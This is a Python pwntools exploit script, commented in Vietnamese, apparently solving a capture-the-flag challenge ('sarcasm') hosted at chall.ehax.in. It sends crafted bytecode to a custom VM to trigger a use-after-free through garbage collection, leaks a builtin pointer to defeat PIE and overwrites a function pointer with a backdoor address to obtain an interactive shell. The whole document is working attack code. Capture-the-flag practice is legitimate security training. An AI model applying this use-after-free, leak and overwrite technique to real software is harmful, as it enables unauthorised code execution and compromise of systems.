from pwn import *

def leb128(n):
    if n == 0: return b'\x00'
    r = bytearray()
    while n > 0:
        b = n & 0x7f
        n >>= 7
        if n > 0:
            b |= 0x80
        r.append(b)
    return bytes(r)

def solve():
    # p = process(['./ld-linux-x86-64.so.2', './sarcasm'], env={'LD_PRELOAD':'./libc.so.6'})
    p = remote('chall.ehax.in', 9999)
    
    bytecode = bytearray()
    
    # Kích thước của toàn bộ các bucket trong Custom Allocator
    sizes = [0x10, 0x20, 0x40, 0x80, 0x100, 0x200, 0x400, 0x800, 0x1000]

    # Bước 1: Khởi tạo 9 Array, tạo Slice rồi Pop để chuẩn bị UAF
    for i, sz in enumerate(sizes):
        bytecode.append(0x20); bytecode += leb128(sz) # Alloc Array
        
        bytecode.append(0x02)                         # Dup
        bytecode.append(0x31); bytecode += leb128(i)  # StoreGlobal(i)
        
        bytecode.append(0x30); bytecode += leb128(i)  # LoadGlobal(i)
        bytecode.append(0x25); bytecode += leb128(0); bytecode += leb128(8) # WriteSlice
        
        bytecode.append(0x30); bytecode += leb128(i)  # LoadGlobal(i)
        bytecode.append(0x22); bytecode += leb128(0); bytecode += leb128(0) # Slice
        
        bytecode.append(0x04)                         # Pop (vứt bỏ Slice)

    # Bước 2: Trigger Garbage Collector
    bytecode.append(0x60) # GC

    # Bước 3: Load Builtin -> 100% sẽ dùng lại 1 trong 9 chunk vừa UAF
    bytecode.append(0x40); bytecode += leb128(0) # LoadBuiltin(0)
    bytecode.append(0x31); bytecode += leb128(9) # Lưu vào Global(9)

    # Bước 4: In 9 Array ra màn hình để Leak Pointer
    for i in range(9):
        bytecode.append(0x30); bytecode += leb128(i)
        bytecode.append(0x23) # WriteStdout

    # Bước 5: Ghi đè địa chỉ mới vào cả 9 Array
    for i in range(9):
        bytecode.append(0x30); bytecode += leb128(i)
        bytecode.append(0x25); bytecode += leb128(0); bytecode += leb128(8) # WriteSlice

    # Bước 6: Kích hoạt Backdoor
    # Hàm yêu cầu 1 tham số, ta push số 0 làm tham số rác vào stack!
    bytecode.append(0x01); bytecode += leb128(0) # Push Int(0)
    bytecode.append(0x30); bytecode += leb128(9) # LoadGlobal(9)
    bytecode.append(0x41); bytecode += leb128(1) # Call(arity=1)

    # --- Thực thi Payload ---
    # 1. Gửi bytecode
    p.send(p32(len(bytecode)) + bytecode)

    # 2. Gửi 72 bytes "AAAAAAAA" để điền vào 9 array khởi tạo (mỗi mảng 8 bytes)
    p.send(b'A' * 8 * 9)

    # 3. Đọc 72 bytes output và tìm chunk chứa địa chỉ bị rò rỉ
    out = p.recvn(72)
    leaked_ptr = 0
    for i in range(9):
        chunk = out[i*8:(i+1)*8]
        if chunk != b'AAAAAAAA':
            leaked_ptr = u64(chunk)
            break
            
    log.success(f"Leaked builtin pointer: {hex(leaked_ptr)}")
    
    # 4. Tính toán địa chỉ Backdoor
    pie_base = leaked_ptr - 0x31d0
    backdoor = pie_base + 0x3000
    log.info(f"PIE base resolved: {hex(pie_base)}")
    log.success(f"Backdoor Address: {hex(backdoor)}")

    # 5. Gửi Payload ghi đè (9 lần để đảm bảo trúng đích)
    p.send(p64(backdoor) * 9)

    # Lấy Shell!
    p.interactive()

if __name__ == "__main__":
    solve()